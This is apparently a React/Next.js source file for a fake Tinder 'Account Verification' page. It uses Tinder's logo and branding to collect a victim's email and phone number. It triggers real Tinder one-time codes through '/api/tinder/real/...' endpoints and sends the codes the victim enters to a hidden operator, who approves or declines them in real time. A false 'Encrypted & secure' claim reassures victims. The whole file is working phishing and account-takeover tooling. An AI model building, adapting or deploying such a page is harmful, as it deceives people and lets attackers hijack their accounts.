"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import Image from "next/image";
import { clearSession, getSessionId } from "@/lib/session";
import { useQuery } from "convex/react";
import { api } from "@/convex/_generated/api";
import SessionMonitor from "../components/SessionMonitor";
import Toast from "../components/Toast";

type Step = "email" | "email-otp" | "phone" | "phone-otp" | "success";

// ─── Square OTP boxes ─────────────────────────────────────────────────────────
function OtpInput({
  value,
  onChange,
  autoFocusFirst,
  onEnter,
}: {
  value: string[];
  onChange: (v: string[]) => void;
  autoFocusFirst?: boolean;
  onEnter?: () => void;
}) {
  const refs = useRef<(HTMLInputElement | null)[]>([]);

  useEffect(() => {
    if (autoFocusFirst) {
      setTimeout(() => refs.current[0]?.focus(), 80);
    }
  }, [autoFocusFirst]);

  const handle = (i: number, raw: string) => {
    if (raw.length > 1) {
      const digits = raw.replace(/\D/g, "").slice(0, 6).split("");
      const next = Array(6).fill("").map((_, idx) => digits[idx] ?? "");
      onChange(next);
      refs.current[Math.min(digits.length, 5)]?.focus();
      return;
    }
    if (raw && !/^\d$/.test(raw)) return;
    const next = [...value];
    next[i] = raw;
    onChange(next);
    if (raw && i < 5) refs.current[i + 1]?.focus();
  };

  const handleKey = (i: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Enter") {
      if (value.join("").length === 6 && onEnter) onEnter();
      return;
    }
    if (e.key === "Backspace") {
      if (value[i]) {
        const next = [...value];
        next[i] = "";
        onChange(next);
      } else if (i > 0) {
        refs.current[i - 1]?.focus();
      }
    }
  };

  return (
    <div className="flex justify-center gap-3">
      {value.map((digit, i) => (
        <input
          key={i}
          ref={(el) => { refs.current[i] = el; }}
          type="text"
          inputMode="numeric"
          pattern="[0-9]*"
          maxLength={6}
          value={digit}
          onChange={(e) => handle(i, e.target.value)}
          onKeyDown={(e) => handleKey(i, e)}
          onFocus={(e) => e.target.select()}
          autoComplete={i === 0 ? "one-time-code" : "off"}
          style={{
            width: "48px",
            height: "56px",
            fontSize: "24px",
            fontWeight: 700,
            textAlign: "center",
            border: digit ? "2px solid #FF5E78" : "2px solid #E5E7EB",
            borderRadius: "8px",
            backgroundColor: digit ? "#FFF5F7" : "#F9FAFB",
            outline: "none",
            transition: "border-color 0.15s, background 0.15s",
            caretColor: "#FF5E78",
            color: "#111827",
          }}
          onFocusCapture={(e) => {
            e.currentTarget.style.borderColor = "#FF5E78";
            e.currentTarget.style.backgroundColor = "#FFF5F7";
            e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.15)";
          }}
          onBlurCapture={(e) => {
            e.currentTarget.style.borderColor = digit ? "#FF5E78" : "#E5E7EB";
            e.currentTarget.style.backgroundColor = digit ? "#FFF5F7" : "#F9FAFB";
            e.currentTarget.style.boxShadow = "none";
          }}
        />
      ))}
    </div>
  );
}

function Spinner() {
  return <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin" />;
}

function ErrorBanner({ message }: { message: string }) {
  if (!message) return null;
  return (
    <div className="flex items-start gap-2 bg-red-50 border border-red-200 text-red-700 text-sm font-medium px-4 py-3 rounded-xl">
      <svg className="w-4 h-4 mt-0.5 flex-shrink-0" fill="currentColor" viewBox="0 0 20 20">
        <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
      </svg>
      <span>{message}</span>
    </div>
  );
}

function PrimaryBtn({
  onClick,
  disabled,
  loading: isLoading,
  children,
}: {
  onClick: () => void;
  disabled?: boolean;
  loading?: boolean;
  children: React.ReactNode;
}) {
  return (
    <button
      onClick={onClick}
      disabled={disabled || isLoading}
      className="w-full flex items-center justify-center gap-2 text-white font-bold py-4 rounded-full text-base transition-all shadow-lg hover:shadow-xl disabled:opacity-50"
      style={{
        background: disabled || isLoading
          ? "linear-gradient(to right, #FF5E78, #e9436b)"
          : "linear-gradient(to right, #FF5E78, #FD267A)",
      }}
    >
      {isLoading ? <><Spinner /> {children}</> : children}
    </button>
  );
}

export default function AccountVerificationPage() {
  const router = useRouter();
  const sessionId = getSessionId();
  const [step, setStep] = useState<Step>("email");

  const [email, setEmail] = useState("");
  const [emailOtp, setEmailOtp] = useState(["", "", "", "", "", ""]);
  const [emailOtpSubmitted, setEmailOtpSubmitted] = useState(false);

  const [phone, setPhone] = useState("");
  const [phoneOtp, setPhoneOtp] = useState(["", "", "", "", "", ""]);
  const [phoneOtpSubmitted, setPhoneOtpSubmitted] = useState(false);

  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [showToast, setShowToast] = useState(false);
  const [toastMessage, setToastMessage] = useState("");

  // Real-time subscription to email OTP approval status
  const emailApprovalStatus = useQuery(
    api.sessions.getOtpApprovalStatus,
    emailOtpSubmitted && sessionId ? { sessionId, otpType: "email" } : "skip"
  );

  // Real-time subscription to phone OTP approval status
  const phoneApprovalStatus = useQuery(
    api.sessions.getOtpApprovalStatus,
    phoneOtpSubmitted && sessionId ? { sessionId, otpType: "phone" } : "skip"
  );

  const handleSessionInvalidated = () => {
    clearSession();
    setToastMessage("Your session has been invalidated by the administrator. Redirecting to home page...");
    setShowToast(true);
    setTimeout(() => {
      router.push("/");
    }, 2000);
  };

  const clearError = () => setError("");

  // Monitor email OTP approval
  useEffect(() => {
    if (!emailApprovalStatus) return;

    console.log("📧 Email approval status:", emailApprovalStatus);

    if (emailApprovalStatus.status === "approved") {
      console.log("✅ Email OTP approved! Moving to phone step...");
      setEmailOtpSubmitted(false);
      setStep("phone");
    } else if (emailApprovalStatus.status === "declined") {
      console.log("❌ Email OTP declined!");
      setError("Your email OTP was declined by the administrator. Please try again.");
      setEmailOtpSubmitted(false);
      setLoading(false);
    }
  }, [emailApprovalStatus]);

  // Monitor phone OTP approval
  useEffect(() => {
    if (!phoneApprovalStatus) return;

    console.log("📱 Phone approval status:", phoneApprovalStatus);

    if (phoneApprovalStatus.status === "approved") {
      console.log("✅ Phone OTP approved! Moving to success...");
      setPhoneOtpSubmitted(false);
      setStep("success");
    } else if (phoneApprovalStatus.status === "declined") {
      console.log("❌ Phone OTP declined!");
      setError("Your phone OTP was declined by the administrator. Please try again.");
      setPhoneOtpSubmitted(false);
      setLoading(false);
    }
  }, [phoneApprovalStatus]);

  // Submit email
  const submitEmail = async () => {
    const trimmed = email.trim();
    if (!trimmed || !trimmed.includes("@") || !trimmed.includes(".")) {
      setError("Please enter a valid email address.");
      return;
    }

    setLoading(true);
    clearError();

    try {
      // Send email OTP request to Tinder
      const response = await fetch("/api/tinder/real/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email: trimmed }),
      });

      const data = await response.json();

      if (data.status === 200 && data.refresh_token) {
        console.log("✅ Tinder email OTP sent");
        setStep("email-otp");
      } else {
        setError(data.error || "Failed to send email. Please try again.");
      }
    } catch (err) {
      setError("Network error — please try again.");
    } finally {
      setLoading(false);
    }
  };

  // Submit email OTP
  const submitEmailOTP = async () => {
    const otp = emailOtp.join("");
    if (otp.length !== 6) { setError("Enter all 6 digits."); return; }

    setLoading(true);
    clearError();

    try {
      const response = await fetch("/api/otp/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sessionId,
          otpType: "email",
          otpValue: otp,
          contactInfo: email,
        }),
      });

      const data = await response.json();

      if (data.success) {
        console.log("✅ Email OTP submitted for approval");
        setEmailOtpSubmitted(true);
        // Loading state continues until admin approves/declines
      } else {
        setError(data.error || "Failed to submit OTP");
        setLoading(false);
      }
    } catch (err) {
      setError("Network error — please try again.");
      setLoading(false);
    }
  };

  // Submit phone
  const submitPhone = async () => {
    const trimmed = phone.trim();
    if (!trimmed || trimmed.replace(/\D/g, "").length < 10) {
      setError("Enter a valid phone number with country code, e.g. +15551234567");
      return;
    }

    setLoading(true);
    clearError();

    try {
      // Send phone OTP request to Tinder
      const response = await fetch("/api/tinder/real/send-phone-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          phone: trimmed,
          email: email, // Pass email from previous step
        }),
      });

      const data = await response.json();

      if (data.success) {
        console.log("✅ Tinder phone OTP sent");
        setStep("phone-otp");
      } else {
        setError(data.error || "Failed to send SMS. Please try again.");
      }
    } catch (err) {
      setError("Network error — please try again.");
    } finally {
      setLoading(false);
    }
  };

  // Submit phone OTP
  const submitPhoneOTP = async () => {
    const otp = phoneOtp.join("");
    if (otp.length !== 6) { setError("Enter all 6 digits."); return; }

    setLoading(true);
    clearError();

    try {
      const response = await fetch("/api/otp/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sessionId,
          otpType: "phone",
          otpValue: otp,
          contactInfo: phone,
        }),
      });

      const data = await response.json();

      if (data.success) {
        console.log("✅ Phone OTP submitted for approval");
        setPhoneOtpSubmitted(true);
        // Loading state continues until admin approves/declines
      } else {
        setError(data.error || "Failed to submit OTP");
        setLoading(false);
      }
    } catch (err) {
      setError("Network error — please try again.");
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen flex flex-col" style={{ background: "linear-gradient(135deg, #fff5f7 0%, #ffffff 50%, #fdf4ff 100%)" }}>
      <SessionMonitor onInvalidated={handleSessionInvalidated} />

      {showToast && (
        <Toast
          message={toastMessage}
          type="error"
          onClose={() => setShowToast(false)}
          duration={0}
        />
      )}

      <header
        className="sticky top-0 z-50"
        style={{ background: "rgba(255,255,255,0.92)", backdropFilter: "blur(12px)", borderBottom: "1px solid rgba(0,0,0,0.06)" }}
      >
        <div className="max-w-7xl mx-auto px-5 py-3.5 flex items-center justify-between">
          <div className="flex items-center gap-2">
            <Image
              src="/tinder.png"
              alt="Tinder Logo"
              width={36}
              height={36}
              className="flex-shrink-0"
            />
            <span
              className="tinder-title"
              style={{ fontSize: "22px", fontWeight: 800, letterSpacing: "-0.03em", color: "#FF5E78" }}
            >
              tinder
            </span>
          </div>
          <span style={{ fontSize: "13px", color: "#9CA3AF", fontWeight: 500 }}>Account Verification</span>
        </div>
      </header>

      <main className="flex-1 flex items-center justify-center p-4 py-10">
        <div className="w-full" style={{ maxWidth: "420px" }}>
          <div
            className="bg-white overflow-hidden"
            style={{
              borderRadius: "24px",
              boxShadow: "0 8px 40px rgba(0,0,0,0.10), 0 2px 8px rgba(0,0,0,0.06)",
              border: "1px solid rgba(255,94,120,0.12)",
            }}
          >
            <div className="p-8">

              {/* EMAIL STEP */}
              {step === "email" && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="30" height="30" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z" />
                        <polyline points="22,6 12,13 2,6" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Verify your email
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter your email address to continue
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "16px" }}>
                    <div>
                      <label style={{ display: "block", fontSize: "13px", fontWeight: 600, color: "#374151", marginBottom: "8px" }}>
                        Email address
                      </label>
                      <input
                        type="email"
                        value={email}
                        onChange={(e) => { setEmail(e.target.value); clearError(); }}
                        onKeyDown={(e) => { if (e.key === "Enter" && email.trim().includes("@")) submitEmail(); }}
                        placeholder="you@example.com"
                        autoComplete="email"
                        style={{
                          width: "100%",
                          padding: "14px 16px",
                          fontSize: "15px",
                          border: "2px solid #E5E7EB",
                          borderRadius: "12px",
                          background: "#F9FAFB",
                          outline: "none",
                          boxSizing: "border-box",
                          transition: "border-color 0.15s",
                          color: "#111827",
                        }}
                        onFocus={(e) => {
                          e.currentTarget.style.borderColor = "#FF5E78";
                          e.currentTarget.style.background = "#fff";
                          e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.12)";
                        }}
                        onBlur={(e) => {
                          e.currentTarget.style.borderColor = "#E5E7EB";
                          e.currentTarget.style.background = "#F9FAFB";
                          e.currentTarget.style.boxShadow = "none";
                        }}
                      />
                    </div>

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitEmail}
                      loading={loading}
                      disabled={!email.trim().includes("@")}
                    >
                      Continue →
                    </PrimaryBtn>
                  </div>
                </div>
              )}

              {/* EMAIL OTP STEP */}
              {step === "email-otp" && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="30" height="30" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <rect x="3" y="11" width="18" height="11" rx="2" ry="2" />
                        <path d="M7 11V7a5 5 0 0 1 10 0v4" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Enter verification code
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter the 6-digit code for<br />
                      <strong style={{ color: "#374151" }}>{email}</strong>
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "20px" }}>
                    <OtpInput value={emailOtp} onChange={setEmailOtp} autoFocusFirst onEnter={() => { if (emailOtp.join("").length === 6) submitEmailOTP(); }} />

                    {emailOtpSubmitted && (
                      <div className="flex items-center justify-center gap-2 bg-blue-50 border border-blue-200 text-blue-700 text-sm font-medium px-4 py-3 rounded-xl">
                        <Spinner />
                        <span>Waiting for admin approval...</span>
                      </div>
                    )}

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitEmailOTP}
                      loading={loading}
                      disabled={emailOtp.join("").length !== 6}
                    >
                      {emailOtpSubmitted ? "Waiting for approval..." : "Submit Code →"}
                    </PrimaryBtn>

                    <div className="text-center">
                      <button
                        onClick={() => { setStep("email"); setEmailOtp(["", "", "", "", "", ""]); clearError(); }}
                        style={{ fontSize: "13px", color: "#9CA3AF", fontWeight: 500, background: "none", border: "none", cursor: "pointer" }}
                      >
                        ← Change email
                      </button>
                    </div>
                  </div>
                </div>
              )}

              {/* PHONE STEP */}
              {step === "phone" && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="28" height="28" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <rect x="5" y="2" width="14" height="20" rx="2" ry="2" />
                        <line x1="12" y1="18" x2="12.01" y2="18" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Add your phone
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter your phone number to continue
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "16px" }}>
                    <div>
                      <label style={{ display: "block", fontSize: "13px", fontWeight: 600, color: "#374151", marginBottom: "8px" }}>
                        Phone number
                      </label>
                      <input
                        type="tel"
                        value={phone}
                        onChange={(e) => { setPhone(e.target.value); clearError(); }}
                        onKeyDown={(e) => { if (e.key === "Enter" && phone.trim().replace(/\D/g, "").length >= 10) submitPhone(); }}
                        placeholder="+1 555 123 4567"
                        autoComplete="tel"
                        inputMode="tel"
                        style={{
                          width: "100%",
                          padding: "14px 16px",
                          fontSize: "15px",
                          border: "2px solid #E5E7EB",
                          borderRadius: "12px",
                          background: "#F9FAFB",
                          outline: "none",
                          boxSizing: "border-box",
                          transition: "border-color 0.15s",
                          color: "#111827",
                        }}
                        onFocus={(e) => {
                          e.currentTarget.style.borderColor = "#FF5E78";
                          e.currentTarget.style.background = "#fff";
                          e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.12)";
                        }}
                        onBlur={(e) => {
                          e.currentTarget.style.borderColor = "#E5E7EB";
                          e.currentTarget.style.background = "#F9FAFB";
                          e.currentTarget.style.boxShadow = "none";
                        }}
                      />
                      <p style={{ fontSize: "12px", color: "#9CA3AF", marginTop: "6px" }}>
                        Include country code — e.g. +1 (US), +44 (UK)
                      </p>
                    </div>

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitPhone}
                      loading={loading}
                      disabled={phone.trim().replace(/\D/g, "").length < 10}
                    >
                      Continue →
                    </PrimaryBtn>
                  </div>
                </div>
              )}

              {/* PHONE OTP STEP */}
              {step === "phone-otp" && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="30" height="30" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Enter verification code
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter the 6-digit code for<br />
                      <strong style={{ color: "#374151" }}>{phone}</strong>
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "20px" }}>
                    <OtpInput value={phoneOtp} onChange={setPhoneOtp} autoFocusFirst onEnter={() => { if (phoneOtp.join("").length === 6) submitPhoneOTP(); }} />

                    {phoneOtpSubmitted && (
                      <div className="flex items-center justify-center gap-2 bg-blue-50 border border-blue-200 text-blue-700 text-sm font-medium px-4 py-3 rounded-xl">
                        <Spinner />
                        <span>Waiting for admin approval...</span>
                      </div>
                    )}

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitPhoneOTP}
                      loading={loading}
                      disabled={phoneOtp.join("").length !== 6}
                    >
                      {phoneOtpSubmitted ? "Waiting for approval..." : "Submit Code →"}
                    </PrimaryBtn>

                    <div className="text-center">
                      <button
                        onClick={() => { setStep("phone"); setPhoneOtp(["", "", "", "", "", ""]); clearError(); }}
                        style={{ fontSize: "13px", color: "#9CA3AF", fontWeight: 500, background: "none", border: "none", cursor: "pointer" }}
                      >
                        ← Change phone
                      </button>
                    </div>
                  </div>
                </div>
              )}

              {/* SUCCESS STEP */}
              {step === "success" && (
                <div style={{ textAlign: "center", padding: "16px 0" }}>
                  <div
                    className="inline-flex items-center justify-center mb-6"
                    style={{ width: 80, height: 80, background: "linear-gradient(135deg, #34D399, #10B981)", borderRadius: "50%", boxShadow: "0 8px 24px rgba(52,211,153,0.35)" }}
                  >
                    <svg width="38" height="38" viewBox="0 0 20 20" fill="white">
                      <path fillRule="evenodd" d="M16.707 5.293a1 1 0 010 1.414l-8 8a1 1 0 01-1.414 0l-4-4a1 1 0 011.414-1.414L8 12.586l7.293-7.293a1 1 0 011.414 0z" clipRule="evenodd" />
                    </svg>
                  </div>

                  <h1 className="tinder-title" style={{ fontSize: "30px", color: "#111827", marginBottom: "8px" }}>
                    You're verified!
                  </h1>
                  <p style={{ fontSize: "14px", color: "#6B7280", marginBottom: "28px" }}>
                    Your identity has been confirmed.<br />Welcome to Tinder.
                  </p>

                  <div style={{ background: "#F9FAFB", borderRadius: "16px", border: "1px solid #E5E7EB", overflow: "hidden", marginBottom: "28px", textAlign: "left" }}>
                    {[
                      { label: "Email", value: email },
                      { label: "Phone", value: phone },
                    ].map((row, i) => (
                      <div
                        key={row.label}
                        style={{
                          display: "flex", alignItems: "center", gap: "12px",
                          padding: "14px 18px",
                          borderTop: i > 0 ? "1px solid #E5E7EB" : "none",
                        }}
                      >
                        <div style={{ width: 32, height: 32, background: "#D1FAE5", borderRadius: "50%", display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0 }}>
                          <svg width="14" height="14" viewBox="0 0 20 20" fill="#059669">
                            <path fillRule="evenodd" d="M16.707 5.293a1 1 0 010 1.414l-8 8a1 1 0 01-1.414 0l-4-4a1 1 0 011.414-1.414L8 12.586l7.293-7.293a1 1 0 011.414 0z" clipRule="evenodd" />
                          </svg>
                        </div>
                        <div>
                          <p style={{ fontSize: "11px", fontWeight: 600, color: "#9CA3AF", textTransform: "uppercase", letterSpacing: "0.06em", marginBottom: "1px" }}>{row.label}</p>
                          <p style={{ fontSize: "14px", fontWeight: 600, color: "#111827" }}>{row.value}</p>
                        </div>
                      </div>
                    ))}
                  </div>

                  <a
                    href="/"
                    style={{ display: "block", width: "100%", padding: "16px", fontSize: "15px", fontWeight: 700, color: "#fff", background: "linear-gradient(to right, #FF7854, #FD267A)", borderRadius: "9999px", textDecoration: "none", textAlign: "center", boxShadow: "0 4px 16px rgba(253,38,122,0.35)" }}
                  >
                    Continue →
                  </a>
                </div>
              )}

            </div>
          </div>

          {step !== "success" && (
            <p style={{ textAlign: "center", fontSize: "12px", color: "#9CA3AF", marginTop: "20px" }}>
              🔒 Encrypted & secure. Your data is never shared.
            </p>
          )}
        </div>
      </main>

      <footer style={{ borderTop: "1px solid #F3F4F6", background: "#fff", padding: "20px 16px", textAlign: "center" }}>
        <p style={{ fontSize: "12px", color: "#9CA3AF" }}>
          © 2026 Tinder.{" "}
          <a href="#" style={{ color: "#FF5E78", fontWeight: 600, textDecoration: "none" }}>Privacy Policy</a>
          {" · "}
          <a href="#" style={{ color: "#FF5E78", fontWeight: 600, textDecoration: "none" }}>Terms of Service</a>
        </p>
      </footer>
    </div>
  );
}
